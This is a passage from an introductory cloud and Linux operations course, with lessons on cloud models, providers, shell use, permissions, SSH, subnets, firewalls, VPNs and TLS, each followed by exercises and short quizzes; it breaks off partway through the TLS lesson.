# Cloud Terminology
Words you will meet every day:

* **Region**: a place, such as Cape Town, with several data centres.
* **Availability zone**: one or more separate data centres in a region. Use two or more so a single failure does not stop you.
* **Instance**: one running virtual machine.
* **Scaling up** (vertical): a larger machine. **Scaling out** (horizontal): more machines.
* **Elasticity**: growing and shrinking automatically with demand.
* **Latency**: how long an answer takes. **Throughput**: how much is handled per second.
* **High availability**: designed to keep working when parts fail.
* **Durability**: the chance that stored data is not lost.
* **SLA**: the provider's written promise. 99.9 percent allows about 43 minutes of downtime a month; 99.99 percent about 4.
* **RPO and RTO**: how much data you can afford to lose, and how quickly you must be back.
* **Egress**: data leaving the cloud, which usually costs money.
* **Managed service**: the provider does the daily upkeep.

When you hear a new term, ask what problem it solves. The answer sticks better than a definition.

## Reading a real sentence

"We run two instances in separate zones behind a managed load balancer, scale out at 70 percent CPU, and have an RPO of five minutes."

In plain words: there are two servers in two different buildings. Something the provider looks after shares the visitors between them. When the servers are busy, more are added. And if a disaster happens, at most the last five minutes of data are lost.

## What 99.9 percent really means

```
Promise      Down per month   Down per year
99%          7 hours 18 min   3.7 days
99.9%        44 min           8.8 hours
99.99%       4.4 min          53 min
```

If your site needs a web server **and** a database, and each is available 99.9 percent of the time, both work together only about 99.8 percent of the time (0.999 x 0.999). Every part you depend on takes its share. Two servers of which only one is needed work the other way: the chance that both fail at once is far smaller.

And an SLA is not a shield. If the provider misses it, you usually receive a small credit on the bill, not your lost sales.

## Try it

Choose a service you use, such as a bank app or a school portal. Decide how much downtime a month its users would accept, and how much data it could lose. Express both with the terms from this lesson. Then write three sentences like the quotation above that describe how you would run it, and translate them for someone who has never worked with computers.

? About how much downtime does 99.9 percent allow per month?
+ 43 minutes
- 4 minutes
- 10 hours
! 0.1 percent of 30 days is about 43 minutes.
? Adding more machines side by side is called what?
+ Scaling out
- Scaling up
- Egress
! Scaling up means using a larger machine.
? Why use two availability zones?
+ If one fails, the other keeps working
- To pay two bills
- It is needed for email
! They are separate data centres.

# Cloud Adoption Benefits
Why do organisations move to the cloud?

* **No large purchase**: pay monthly instead of buying servers.
* **Speed**: a new server in minutes, not weeks.
* **Scaling**: add capacity for exam results day and remove it afterwards.
* **Reach**: serve users from a region near them.
* **Reliability**: several data centres, so one failure does not stop you.
* **Managed services**: the provider handles backups, updates and hardware.

It is not automatically cheaper. A machine left on day and night, unused, costs the same as a busy one. A steady, predictable load may be cheaper on hardware you own.

Common ways to move are known as the "Rs": **rehost** (move as it is), **replatform** (small changes, such as a managed database), **refactor** (redesign for the cloud), **retire** (switch it off) and **retain** (leave it where it is).

Begin with something small and low-risk. Learn, then move the important systems. Count the real costs: training, data transfer, running both systems for a while, and the possible difficulty of leaving later, called **lock-in**.

## A decision for one small company

A transport firm has an ageing server in an office in Enugu. It holds the bookings, the email and a folder of scanned documents.

```
Part                  Choice      Why
Email                 replace     move to a ready service; nobody should run mail
Booking system        rehost      works well; move it as it is, improve later
Scanned documents     replatform  put into object storage with a backup
Old payroll program   retain      runs until the new one starts in January
Fax gateway           retire      nobody has used it since 2023
```

Making the list produced the first saving, before any move: one thing could simply be switched off.

## Counting honestly

Compare **all** the costs over three years. For the old server: purchase, electricity and generator fuel, somebody's time, spare parts, and a day without bookings when it fails. For the cloud: monthly charges, data transfer, support, a faster internet connection and training. People often compare only the price of the server with the monthly bill, and reach the wrong answer in either direction.

Ask what happens without internet, as well. If the office connection fails for a day, can staff still take bookings on paper or on a phone's data?

## Try it

Take an organisation you know and list everything it runs on its own computers. Assign each one of the five "Rs", with a reason. For the most important system, estimate the three-year cost in both places, and mark each guess. Which number would you check first, because a mistake there would change the decision?

? Which benefit helps most on exam results day?
+ Adding capacity for a short time
- Buying larger servers
- Having fewer users
! You remove the extra capacity when the rush is over.
? Is the cloud always cheaper?
+ No, unused or steady heavy use can cost more
- Yes, always
- Yes, for large companies only
! It depends on how you use it.
? What does "rehost" mean?
+ Moving a system as it is
- Redesigning it completely
- Switching it off
! It is quick but brings few cloud advantages.

# Cloud Service Models (IaaS, PaaS, SaaS)
**Cloud computing** means renting computers, storage and software over the internet and paying for what you use. The three service models differ in how much you manage yourself.

* **IaaS** (infrastructure as a service): you rent virtual machines, disks and networks. You look after the operating system and everything above it. Examples: Amazon EC2, Google Compute Engine.
* **PaaS** (platform as a service): you supply the code; the provider runs it. Examples: Google App Engine, Heroku, Vercel.
* **SaaS** (software as a service): you just use the finished program. Examples: Gmail, Slack, QuickBooks Online.

Think of food. IaaS is renting a kitchen, PaaS is handing your recipe to a cook, and SaaS is eating at a restaurant.

There is also **serverless**, or functions as a service: your code runs only when called, and you pay per use. AWS Lambda is the best-known example.

More control brings more work. Start as high up as you can, and move down only when you need something the higher level cannot do.

Whatever you choose, some duties stay with you: your data, and who has access to it.

## The same website, three times

You want to run a small web shop.

* **IaaS**: rent a virtual machine. Install Linux updates, a web server, Node, a database, certificates and backups. Full control, and every Sunday evening something needs you.
* **PaaS**: push your code. The platform builds it, runs it, renews the certificate and restarts it after a crash. You choose a plan for the database.
* **SaaS**: open an account with a shop service such as Shopify. Add your products. There is no code, and also no way to do something the service does not offer.

```
Who looks after...      IaaS      PaaS      SaaS
building, power, disk   provider  provider  provider
operating system        YOU       provider  provider
the application         YOU       YOU       provider
your data and users     YOU       YOU       YOU
```

The last row never changes. If you choose a weak password or give everyone admin rights, no service model will save you.

## Choosing

Ask what makes your organisation different. A shop is different because of its products, not because of its web server, so SaaS or PaaS is right. A company that sells video processing may need special machines, so IaaS is worth the effort. Pay others for what is ordinary, and spend your own time on what is special.

## Try it

List six online tools you use and sort them into the three models. Then take one project and write what you would have to do each month under IaaS and under PaaS. Put a price on your own hours. At what monthly fee would the platform stop being the cheaper choice?

? You rent a virtual machine and install the software yourself. Which model is this?
+ IaaS
- PaaS
- SaaS
! You manage the operating system and everything above it.
? Which is an example of SaaS?
+ Gmail
- A virtual machine
- A network cable
! You use the finished software.
? What always remains your responsibility?
+ Your data and who can access it
- The provider's building
- The physical disks
! No service model takes that over.

# Deployment Models (Public, Private, Hybrid)
Where the computers are, and who shares them, gives four models.

* **Public cloud**: a provider such as AWS serves many customers on shared equipment, kept apart by software. No upfront cost, and it grows quickly.
* **Private cloud**: equipment for one organisation, in its own building or hosted. More control, but you pay for it even when idle.
* **Hybrid**: both, connected. A bank might keep its core records at home and run its website in a public cloud.
* **Multi-cloud**: services from more than one public provider.

Reasons to keep something private include laws on where data may be stored, very old systems, or a steady heavy load that is cheaper to own.

Hybrid and multi-cloud sound safe but add work: two sets of tools, skills, networks and bills. Choose them for a clear reason, not only to avoid depending on one company.

**Region** matters too. A server in Johannesburg answers a user in Lagos differently from one in Virginia. Check speed, price, available services and local data rules, such as Nigeria's NDPA, before you choose.

## Three organisations, three answers

* **A new delivery app.** Nobody knows whether it will have 100 users or 100,000. Public cloud: start small, grow in minutes and stop paying if it fails.
* **A hospital** with a records system from 2009 that must stay in its building. Hybrid: the old system stays, while online appointments run in a public cloud and send bookings to it through an encrypted connection.
* **A television company** that converts video day and night at a steady rate. Its own machines may well be cheaper, because they are never idle.

Look at the pattern: uncertainty favours public cloud, old systems and rules lead to hybrid, and steady heavy work can justify owning.

## Measuring distance

A region that looks close on a map may not be the fastest one. Internet cables follow their own routes. Measure it from where your users are:

```bash
for r in af-south-1 eu-west-1 eu-west-2 us-east-1; do
  printf "%-12s" "$r"
  curl -s -o /dev/null -w "%{time_connect}\n" "https://dynamodb.$r.amazonaws.com/ping"
done
```

Repeat it at different times of day and from more than one network. Then compare the prices and services in the best two regions, since not every region offers everything.

## Try it

Run the test from your own connection and rank the regions. Then find out what your country's data protection law says about storing personal data abroad, using an official source. For one organisation you know, recommend a model and a region in half a page, and include one reason against your own recommendation.

? A bank keeps records on its own servers and its website in AWS. What is this?
+ Hybrid cloud
- Public cloud
- SaaS
! It joins private and public.
? What is a drawback of multi-cloud?
+ More tools, skills and bills to manage
- It works in one country only
- It has no security
! The extra effort needs a good reason.
? What should you consider when choosing a region?
+ Speed for users, price and data rules
- The region's flag
- The colour of the building
! Distance adds delay, and laws may restrict where data goes.

# Major Cloud Providers Overview
Three providers lead worldwide:

* **Amazon Web Services (AWS)**: the oldest and largest, with the widest choice of services and many jobs.
* **Microsoft Azure**: strong in companies that already use Windows, Microsoft 365 and Active Directory.
* **Google Cloud (GCP)**: known for data, machine learning and Kubernetes, which began at Google.

Others include Oracle Cloud, IBM Cloud, Alibaba Cloud, and simpler ones such as **DigitalOcean** and **Hetzner**. **Cloudflare** and **Vercel** focus on the web.

The ideas are the same under different names:

* Virtual machine: EC2, Virtual Machines, Compute Engine
* File storage: S3, Blob Storage, Cloud Storage
* Functions: Lambda, Azure Functions, Cloud Run functions
* Managed Kubernetes: EKS, AKS, GKE

Learn **one** well. The second takes a fraction of the time. If you are unsure, look at job adverts where you want to work.

All offer free tiers for beginners. Read the limits, set a spending alert on the first day, turn on two-step sign-in, and delete what you are not using.

## One small system in three dialects

A photo-sharing site needs somewhere to run code, somewhere to keep pictures, a database and a queue:

```
Need               AWS            Azure                 Google Cloud
Run a container    Fargate        Container Apps        Cloud Run
Store pictures     S3             Blob Storage          Cloud Storage
SQL database       RDS            Azure SQL             Cloud SQL
Queue              SQS            Service Bus           Pub/Sub
Who may do what    IAM            Entra ID and RBAC     IAM
Watch it           CloudWatch     Azure Monitor         Cloud Monitoring
```

Learn the left-hand column first. When somebody in an interview asks about a product you have never used, you can say, "That is their queue. I have used SQS, and I would check how it handles repeats and ordering." That is an honest and strong answer.

## The first 20 minutes in a new account

1. Turn on two-step sign-in for the main (root) account and store its details safely.
2. Create a separate user or sign-in for daily work.
3. Set a budget alert at a very small amount, such as $5.
4. Choose one region and stay in it. Things forgotten in another region are a classic cause of surprise bills.
5. Write down everything you create, and delete it when you finish.

## Try it

Look at 15 job adverts for cloud roles where you would like to work, and count which provider they name. Open a free account with the most common one and do the five steps above. Then create a storage bucket, upload a file, download it and delete both. Check the billing page the next day: is there anything you did not expect?

? Which provider is known for its close fit with Windows and Microsoft 365?
+ Azure
- DigitalOcean
- Google Cloud
! Many companies extend their existing Microsoft setup.
? What is the AWS name for file (object) storage?
+ S3
- EC2
- Lambda
! EC2 is virtual machines; Lambda is functions.
? What should you do on the first day of a new cloud account?
+ Set a spending alert and turn on two-step sign-in
- Start the largest machine
- Share the password with the team
! These two steps prevent the most painful surprises.

# Linux Command Line Basics
Most servers run **Linux**, and you control them by typing.

```bash
pwd                      # where am I?
ls -la                   # list everything, with details
cd /var/log              # go to a folder
mkdir -p app/logs        # make folders
cp a.txt b.txt           # copy
mv b.txt old.txt         # move or rename
rm old.txt               # delete, with no bin to restore from
less syslog              # read a long file; q to quit
tail -f app.log          # follow new lines as they arrive
grep -i "error" app.log  # find lines
```

The strength is in joining commands. The pipe `|` sends one command's output to the next:

```bash
grep "404" access.log | awk '{print $7}' | sort | uniq -c | sort -rn | head
```

This lists the ten missing pages requested most often.

`>` writes output to a file, replacing it. `>>` adds to the end.

Press **Tab** to complete names, the up arrow for earlier commands, `Ctrl + R` to search them and `Ctrl + C` to stop. `man ls` opens the manual.

Read twice before you press Enter on `rm -r`, above all with `sudo`.

## Solving a real question with pipes

"Who is sending so many requests to our server?" An access log line looks like this:

```
203.0.113.9 - - [04/Mar/2026:09:12:07 +0100] "GET /shop HTTP/1.1" 200 5123
```

Build the answer one step at a time, and look after each step:

```bash
head -3 access.log                                       # what does it look like?
awk '{print $1}' access.log | head -3                    # only the address
awk '{print $1}' access.log | sort | uniq -c | sort -rn | head -5
```

Then ask the next question: what does the busiest address want?

```bash
grep '^203.0.113.9 ' access.log | awk '{print $7}' | sort | uniq -c | sort -rn | head
```

`sort` must come before `uniq`, because `uniq` compares only neighbouring lines. That is the most common mistake with this pattern.

## Deleting without regret

```bash
find . -name "*.tmp" -mtime +7           # look at the list first
find . -name "*.tmp" -mtime +7 -delete   # the same command, now for real
```

Replace a dangerous command with a harmless one (`ls` for `rm`, or no `-delete`), check the output, and then run the real thing. In a script, never write `rm -rf "$DIR/"*` without being sure that `DIR` is set. If it is empty, that means `/*`.

## Try it

Make a log with at least 20 lines like the one above, or use a real one. Find the five most common addresses, the number of errors (status 500 and above) and the busiest hour. Write down each pipeline. Then explain one of them, piece by piece, to someone else. Which part would you look up in `man` first?

? What does the pipe | do?
+ Sends one command's output to another
- Deletes a file
- Opens a new window
! It lets small tools work together.
? What is the difference between > and >>?
+ > replaces the file; >> adds to it
- They are the same
- >> deletes the file
! Using > by mistake can wipe a file.
? How do you watch new lines in a log as they arrive?
+ tail -f app.log
- ls app.log
- rm app.log
! The -f option means follow.

# File Systems & Permissions
Linux has one tree that starts at `/`. Some places to know: `/etc` holds settings, `/var/log` logs, `/home` people's files, `/tmp` temporary files.

`ls -l` shows who may do what:

```
-rwxr-x--- 1 ada devs 2048 Mar 4 09:12 deploy.sh
```

After the first character come three groups of three: **owner** (`rwx`), **group** (`r-x`) and **others** (`---`). `r` is read, `w` is write, `x` is run. On a folder, `x` means permission to enter.

As numbers: r = 4, w = 2, x = 1. So `rwxr-x---` is 750.

```bash
chmod 640 config.yml        # owner reads and writes, group reads
chmod u+x deploy.sh         # let the owner run it
sudo chown ada:devs app/    # change owner and group
df -h                       # free disk space
du -sh * | sort -h          # what is taking it?
```

Never "fix" a problem with `chmod 777`. That lets every user on the machine change the file. Find out which user needs which access and give only that.

Private SSH keys must be `600`, or SSH refuses to use them.

A full disk causes strange failures. Check `df -h` early when a server behaves oddly.

## Solving "Permission denied"

The app runs as the user `app` and cannot write its log. Do not guess. Look:

```bash
id app                              # which groups is it in?
namei -l /srv/orders/logs/app.log   # rights on every folder along the way
sudo -u app touch /srv/orders/logs/test   # try it as that user
```

`namei` is very useful, because the problem is often not the file but a **folder above it** without `x` for this user. Suppose the logs folder belongs to `root`. The repair is exact:

```bash
sudo chown app:app /srv/orders/logs
sudo chmod 750 /srv/orders/logs
```

`chmod 777` would also have made the error disappear, and would have let any other program on the machine change your files.

## "No space left on device", but there is space

Check two more things:

```bash
df -i                                  # out of inodes? millions of tiny files
sudo lsof +L1                          # deleted files that a program still holds
```

If someone deletes a huge log while the app is still writing to it, the space is not given back until the app closes the file. Restarting the service frees it. To empty a log in use, run `truncate -s 0 app.log` instead of `rm`.

## Try it

Create a folder for a team of two users, where both can add files and read each other's, and nobody else can enter. Test it with `sudo -u` for each user and for a third. (Look up what `chmod g+s` does on a folder.) Then translate these into words: 644, 600, 755 and `drwxrws---`.

? What does 640 allow?
+ Owner reads and writes, group reads, others nothing
- Everyone can do everything
- Only running the file
! 6 is 4+2, 4 is read, and 0 is nothing.
? Why avoid chmod 777?
+ Any user on the machine could change the file
- It deletes the file
- It is slow
! Give only the access that is needed.
? Which command shows free disk space?
+ df -h
- pwd
- chmod
! The -h option gives readable sizes.

# Process Management
A **process** is a running program with its own number, the **PID**.

```bash
ps aux | grep node       # find it
top                      # live view; htop is friendlier
free -h                  # memory
kill 4312                # ask politely to stop (SIGTERM)
kill -9 4312             # force (SIGKILL), last resort
ss -tlnp                 # which program listens on which port?
```

Try plain `kill` first. It lets the program finish writing files and close connections. `-9` gives it no chance to tidy up.

A program started in your terminal ends when you leave. On servers, **systemd** starts services at boot and restarts them after a crash:

```ini
[Unit]
Description=Orders API
After=network.target

[Service]
User=app
WorkingDirectory=/srv/orders
ExecStart=/usr/bin/node server.js
Restart=on-failure

[Install]
WantedBy=multi-user.target
```

```bash
sudo systemctl enable --now orders
systemctl status orders
journalctl -u orders -f        # follow its logs
```

Note `User=app`: never run a service as root unless there is no other way.

If a process vanishes without a message, check `journalctl -k | grep -i oom`. Linux may have ended it because memory ran out.

## A slow server, step by step

"The site is slow." You sign in and spend two minutes looking before you touch anything:

```bash
uptime                       # load, compared with the number of cores (nproc)
free -h                      # is "available" nearly zero?
df -h                        # is a disk full?
ps aux --sort=-%cpu | head -5
ps aux --sort=-%mem | head -5
ss -s                        # how many connections?
journalctl -p err --since "1 hour ago" | tail
```

A load of 8 on a machine with 2 cores means that about four times as much is waiting as it can handle. A load of 8 with 16 cores is relaxed. The number has no meaning without the number of cores.

If memory is nearly gone and swap is in use, everything becomes slow, although the CPU looks bored. Find out which process is growing and since when, before you restart it. A restart hides the evidence.

## Giving a service limits

Add these to the `[Service]` part of its unit, so that one hungry program cannot take the machine down:

```ini
MemoryMax=512M
RestartSec=5
```

If it passes 512 MB, only that service is stopped and restarted, while SSH and everything else keep working. Run `systemctl daemon-reload` and restart the service after a change.

## Try it

Start a program that uses a lot of CPU, such as `yes > /dev/null &`, and find it with `top`. End it with a normal `kill`, and check that it has gone. Then write a small service with systemd, make it crash on purpose and watch it return in `journalctl -f`. What would tell you, a week later, that it had been restarting every five minutes?

? Why try kill before kill -9?
+ It lets the program close down properly
- It is shorter to type
- kill -9 only works on files
! A forced stop can lose data.
? What does systemd do for a service?
+ Starts it at boot and restarts it after a crash
- Writes its code
- Designs its logo
! You do not need to keep a terminal open.
? A process disappears without an error. What might have happened?
+ Linux ended it because memory ran out
- The screen was off
- It finished downloading
! Look for "oom" in the kernel log.

# Shell Scripting (bash/sh)
A **shell script** is a file of commands, so you can repeat a job exactly.

```bash
#!/usr/bin/env bash
set -euo pipefail

src="${1:?Usage: backup.sh <folder>}"
dest="/backups/$(date +%F)-$(basename "$src").tar.gz"

if [[ ! -d "$src" ]]; then
  echo "Not a folder: $src" >&2
  exit 1
fi

tar -czf "$dest" "$src"
echo "Saved $dest"

find /backups -name "*.tar.gz" -mtime +14 -delete
```

The second line prevents much trouble: `-e` stops at the first error, `-u` treats an unset variable as an error, and `pipefail` notices failures inside pipes.

Always put variables in **double quotes**. Without them, a folder called `My Files` becomes two words, and `rm $file` may delete the wrong thing.

Every command returns an **exit code**: 0 for success, anything else for failure. Your script should do the same so other tools can tell.

Make it runnable with `chmod +x`, and check it with **ShellCheck**, which finds common mistakes. To run it each night, use `cron` or a systemd timer.

When a script passes about 100 lines or needs complicated data, move to Python.

## A script that can be trusted at night

```bash
#!/usr/bin/env bash
set -euo pipefail

log()  { printf '%s %s\n' "$(date -Is)" "$*"; }
fail() { log "ERROR $*" >&2; exit 1; }

url="${1:?Usage: check-site.sh <url> [seconds]}"
limit="${2:-3}"

tmp="$(mktemp)"
trap 'rm -f "$tmp"' EXIT

code="$(curl -sS -o "$tmp" -w '%{http_code}' --max-time "$limit" "$url")" \
  || fail "$url did not answer within ${limit}s"

[[ "$code" == 200 ]] || fail "$url answered $code"
grep -qi "</html>" "$tmp" || fail "$url sent an incomplete page"
log "OK $url"
```

`trap` removes the temporary file however the script ends. `${2:-3}` supplies a default. Each failure says what went wrong, and the exit code lets another program react.

## Finding the fault

Run `bash -n script.sh` to check the grammar without running anything, `shellcheck script.sh` for common mistakes, and `bash -x script.sh` to see each line with its real values.

Three traps: there are no spaces around `=` (`name=Ada`). `[ $x == "" ]` breaks when `x` contains a space, so use `[[ ]]` and quotes. And with cron, the script starts with a very short `PATH` in another folder, so use full paths.

## Try it

Write a script that takes a folder and reports its size, the number of files and the three largest. Refuse politely if the folder is missing. Test it with a name that contains a space, an empty folder and no argument at all. Then run ShellCheck and repair what it finds. Which warning would really have hurt you one day?

? What does set -e do?
+ Stops the script at the first error
- Makes it faster
- Hides all messages
! Otherwise it would carry on after a failure.
? Why put variables in double quotes?
+ Values with spaces stay in one piece
- It is prettier
- It encrypts them
! Without quotes, they may be split into several words.
? What does an exit code of 0 mean?
+ Success
- Failure
- Zero lines were read
! Any other number signals a problem.

# Remote Access (SSH)
**SSH** gives you a secure command line on another computer. Use **keys**, not passwords: a private key that stays with you and a public key you put on the server.

```bash
ssh-keygen -t ed25519 -C "work laptop"
ssh-copy-id ada@203.0.113.10
ssh ada@203.0.113.10
scp report.pdf ada@203.0.113.10:/tmp/       # copy a file
```

Protect the private key with a passphrase, and never send it to anyone. If you need access to be given to you, send the file ending in `.pub`.

Save details in `~/.ssh/config`:

```
Host shop
  HostName 203.0.113.10
  User ada
  IdentityFile ~/.ssh/id_ed25519
```

Now `ssh shop` is enough.

A **tunnel** reaches something private: `ssh -L 5433:localhost:5432 shop` makes the server's database available on your own port 5433.

Secure the server: in `/etc/ssh/sshd_config` set `PasswordAuthentication no` and `PermitRootLogin no`. Keep your current session open while you test a new one, or you may lock yourself out.

Better still, do not open port 22 to the world. Cloud tools such as AWS Session Manager give access without it.

## When it does not connect

The error tells you how far you came:

```
Could not resolve hostname        a spelling mistake, or DNS
Connection timed out              a firewall, or the wrong address
Connection refused                machine reached; SSH is not running there
Host key verification failed      the machine is not the one you knew
Permission denied (publickey)     wrong user or key, or bad file rights
```

For the last, run `ssh -v shop` and read which keys it offers. On the server, check that `~/.ssh` is `700` and `authorized_keys` is `600`, and look in `journalctl -u ssh`.

Take the "host key" message seriously. If you have just rebuilt the server, it is expected, and `ssh-keygen -R hostname` removes the old key. If you changed nothing, somebody may be standing between you and the server. Ask before you continue.

## Going through one door

Private servers often sit behind a single **jump host**:

```
Host jump
  HostName 203.0.113.10
  User ada

Host db
  HostName 10.0.11.7
  User ada
  ProxyJump jump
```

Now `ssh db` goes through the first machine by itself, and your key never leaves your laptop. Avoid agent forwarding (`-A`) to machines you do not fully trust, since an administrator there could use your key while you are connected.

## Try it

Set up key-only access to a virtual machine or a spare computer. Produce at least three of the errors above on purpose and note how each looks. Then change the SSH settings to forbid passwords, test in a **second** window and only then close the first. What was your way back in, if the test had failed?

? Which key do you put on the server?
+ The public key
- The private key
- Both
! The private key never leaves your computer.
? What does PasswordAuthentication no achieve?
+ Password guessing no longer works
- Nobody can sign in
- Files are deleted
! Only people with an accepted key can get in.
? Why keep your current session open when changing SSH settings?
+ In case the new settings lock you out
- To save electricity
- SSH requires two windows
! You can still undo a mistake.

# IP Addressing & Subnets
Every device on a network has an **IP address**. An IPv4 address has four numbers from 0 to 255, such as `10.0.1.25`.

Some ranges are **private**, for use inside networks only: `10.0.0.0/8`, `172.16.0.0/12` and `192.168.0.0/16`.

**CIDR** notation gives a range. The number after the slash says how many of the 32 bits are fixed:

* `/16`: 65,536 addresses
* `/24`: 256
* `/28`: 16
* `/32`: exactly one

Each step up halves the size.

In the cloud you create a private network, called a **VPC** (or VNet), and divide it into **subnets**:

* `10.0.0.0/16`: the whole VPC
* `10.0.1.0/24`: public subnet, with a route to the internet, for the load balancer
* `10.0.11.0/24`: private subnet, for apps and databases

Repeat both in a second availability zone.

Machines in private subnets reach out, for updates, through a **NAT gateway**, but nobody can start a connection to them from outside.

Plan ahead: make the VPC generous, and never overlap ranges with networks you may join later. Changing addresses afterwards is painful. AWS also keeps five addresses in each subnet for itself.

## Planning a network on one page

```python
import ipaddress

vpc = ipaddress.ip_network("10.20.0.0/16")
blocks = vpc.subnets(new_prefix=20)          # sixteen blocks of 4,096

for name in ["public-a", "public-b", "app-a", "app-b", "db-a", "db-b"]:
    net = next(blocks)
    print(f"{name:10}{str(net):18}{net.num_addresses - 5} usable in AWS")

print("10.20.37.9 is in app-a:",
      ipaddress.ip_address("10.20.37.9") in ipaddress.ip_network("10.20.32.0/20"))
print("overlaps the office:",
      vpc.overlaps(ipaddress.ip_network("10.20.128.0/17")))
```

Six blocks are used and ten remain for later. The last line is the check people forget. If the office already uses part of the same range, a VPN between them will not work properly.

Containers use more addresses than you expect. In some Kubernetes set-ups, each pod takes one from the subnet, so a `/24` can be full with only a few machines.

## Public or private?

A subnet is "public" for one reason: its route table sends `0.0.0.0/0` to an internet gateway. Nothing else about it is special. If a machine "in a public subnet" cannot be reached, check the route, then whether it has a public address, and then the security group.

## Try it

Run the script and change it for a company with three zones and four kinds of subnet. Leave room to double. Then work out on paper: how many addresses are in a `/26`, and which `/24` does `172.16.45.200` belong to? Check with Python. Finally, look up the address range of your home network. Would it clash with your plan?

? How many addresses are in a /24?
+ 256
- 24
- 65,536
! 32 − 24 leaves 8 bits, and 2 to the power 8 is 256.
? Where should a database usually go?
+ In a private subnet
- In a public subnet
- Outside the network
! It should not be reachable from the internet.
? What does a NAT gateway do?
+ Lets private machines reach out without being reachable
- Stores files
- Gives names to websites
! Connections can only start from inside.

# Firewalls & Security Groups
A **firewall** decides which traffic is let through, by address, port and direction. The basic rule is: **block everything, then allow what is needed**.

In AWS there are two kinds:

* **Security groups** belong to a machine. They only have "allow" rules and are **stateful**: if a request is allowed in, the reply may leave.
* **Network ACLs** belong to a subnet. They can allow or deny, and are **stateless**: you must allow the reply too.

For most work, security groups are enough.

A typical set-up:

* **Load balancer**: allow 443 from anywhere.
* **App**: allow 3000 only from the *load balancer's security group*.
* **Database**: allow 5432 only from the *app's security group*.

Referring to a group instead of addresses means that new servers work without a rule change.

Common ports: 22 SSH, 80 HTTP, 443 HTTPS, 3306 MySQL, 5432 PostgreSQL.

The classic mistake is opening 22 or a database port to `0.0.0.0/0`, which means the whole internet. Scanners find it within minutes.

A connection that **times out** usually means a firewall. One that is **refused** means you got there, but nothing is listening. That difference saves a lot of guessing.

## Writing the rules for a shop

```hcl
resource "aws_security_group" "lb" {
  name   = "shop-lb"
  vpc_id = var.vpc_id
}
resource "aws_security_group" "app" {
  name   = "shop-app"
  vpc_id = var.vpc_id
}

resource "aws_vpc_security_group_ingress_rule" "lb_https" {
  security_group_id = aws_security_group.lb.id
  cidr_ipv4         = "0.0.0.0/0"
  from_port         = 443
  to_port           = 443
  ip_protocol       = "tcp"
}

resource "aws_vpc_security_group_ingress_rule" "app_from_lb" {
  security_group_id            = aws_security_group.app.id
  referenced_security_group_id = aws_security_group.lb.id
  from_port                    = 3000
  to_port                      = 3000
  ip_protocol                  = "tcp"
}
```

Only one rule mentions the whole internet, and only for HTTPS. You could add ten more app servers without touching this.

Groups made with Terraform have no outgoing rule until you add one. If the app cannot reach anything, that is probably why.

## Finding the blocked step

Test from where the connection starts, and not from your laptop:

```bash
nc -zv -w 3 10.0.11.7 5432
```

"Timed out" suggests a security group, a network ACL or a missing route. "Refused" means that the machine answered and the database is not listening on that address. "Succeeded" means that the network is fine, so look at the username, the password or TLS.

## Try it

Draw a system with a load balancer, two app servers, a database and an office from which staff do maintenance. Write every rule as "from, to, port, why". Then remove one at a time in your mind and say what would stop working. Is there any rule for which you could not write the "why"? Those are the ones to delete.

? What does 0.0.0.0/0 mean in a rule?
+ Any address on the internet
- No address
- Only your computer
! Use it only for public services such as HTTPS.
? How should the database group allow the app?
+ By naming the app's security group as the source
- By opening the port to everyone
- By turning off the firewall
! New app servers are then covered automatically.
? A connection times out. What is the likely cause?
+ A firewall is dropping the traffic
- The service said no
- The password is wrong
! "Refused" would mean nothing is listening on that port.

# VPNs & Private Networking
A **VPN** builds an encrypted tunnel over the internet, so that distant places act as one private network.

* **Client VPN**: a person's laptop joins the company network. **WireGuard** is modern and simple; **OpenVPN** is older and very common.
* **Site-to-site VPN**: joins an office to the cloud, using **IPsec**.

To connect cloud networks:

* **Peering** joins two VPCs directly. It does not pass on: if A joins B and B joins C, A still cannot reach C.
* A **transit gateway** is a central hub for many networks.
* A **private endpoint** lets you use a cloud service, such as storage, without leaving the private network.
* A **dedicated line**, such as AWS Direct Connect, is a private cable with steady speed. It costs more and takes weeks to set up.

Address ranges must **not overlap**, so plan them early.

A VPN alone is not full security. Once inside, someone with stolen details might reach everything. **Zero trust** checks every request, whoever and wherever it comes from. Tools such as Tailscale and Cloudflare Access give people one app instead of the whole network.

For your own practice, two machines and WireGuard teach a lot in an afternoon.

## A tunnel between two machines

WireGuard needs a pair of keys on each side and one short file. On the server, `/etc/wireguard/wg0.conf`:

```ini
[Interface]
Address = 10.99.0.1/24
ListenPort = 51820
PrivateKey = <server private key>

[Peer]
PublicKey = <laptop public key>
AllowedIPs = 10.99.0.2/32
```

On the laptop:

```ini
[Interface]
Address = 10.99.0.2/24
PrivateKey = <laptop private key>

[Peer]
PublicKey = <server public key>
Endpoint = 203.0.113.10:51820
AllowedIPs = 10.99.0.0/24
PersistentKeepalive = 25
```

```bash
umask 077; wg genkey | tee private.key | wg pubkey > public.key
sudo wg-quick up wg0
ping 10.99.0.1
sudo wg show            # "latest handshake" proves that it works
```

`AllowedIPs` on the laptop decides **what goes through the tunnel**. Here, only the private network does. With `0.0.0.0/0`, everything would.

## A cheaper way to reach storage

Machines in private subnets often send gigabytes to S3 through a NAT gateway, which charges for each gigabyte. A gateway endpoint for S3 is free on AWS and keeps the traffic private. Checking for this is one of the quickest savings in many accounts.

## Try it

Connect two machines with WireGuard. Confirm that a web server listening only on `10.99.0.1` can be reached through the tunnel and not from outside. Then remove the peer from the server and watch access end. Compare this with a stolen laptop in your organisation: how long would it take you to cut it off, and who would know how?

? VPC A is peered with B, and B with C. Can A reach C?
+ No, peering does not pass on
- Yes, automatically
- Only at night
! You need direct peering or a transit gateway.
? What connects an office network to the cloud?
+ A site-to-site VPN
- A web browser
- A security group
! It joins whole networks rather than one laptop.
? What does zero trust mean?
+ Check every request, wherever it comes from
- Never hire anyone
- Allow anyone inside the office
! Being on the network does not prove you are safe.

# TLS/SSL Basics
**TLS** protects data as it travels. It is the S in HTTPS. **SSL** is the old, unsafe version, but the name lives on.

It gives three things: **encryption** (others cannot read it), **integrity** (nobody can change it unnoticed) and **authentication** (this really is that site).

A **certificate** links a domain name to a public key. A **certificate authority (CA)** that browsers trust signs it after checking that you control the domain.

**Let's Encrypt** gives certificates free:

```bash
sudo certbot --nginx -d example.com -d www.example.com
openssl s_client -connect example.com:443 -servername example.com </dev/null \
  | openssl x509 -noout -dates
```

The second command shows when a certificate ends. Expired certificates are a famous cause of outages, so **renew automatically and set an alert** as well. Their permitted lifetime is getting shorter, which makes renewing by hand impractical. In the cloud, AWS Certificate Manager and similar services do it for you.

Good settings: allow only TLS 1.2 and 1.3, send HTTP to HTTPS, and add an HSTS header when you are sure.

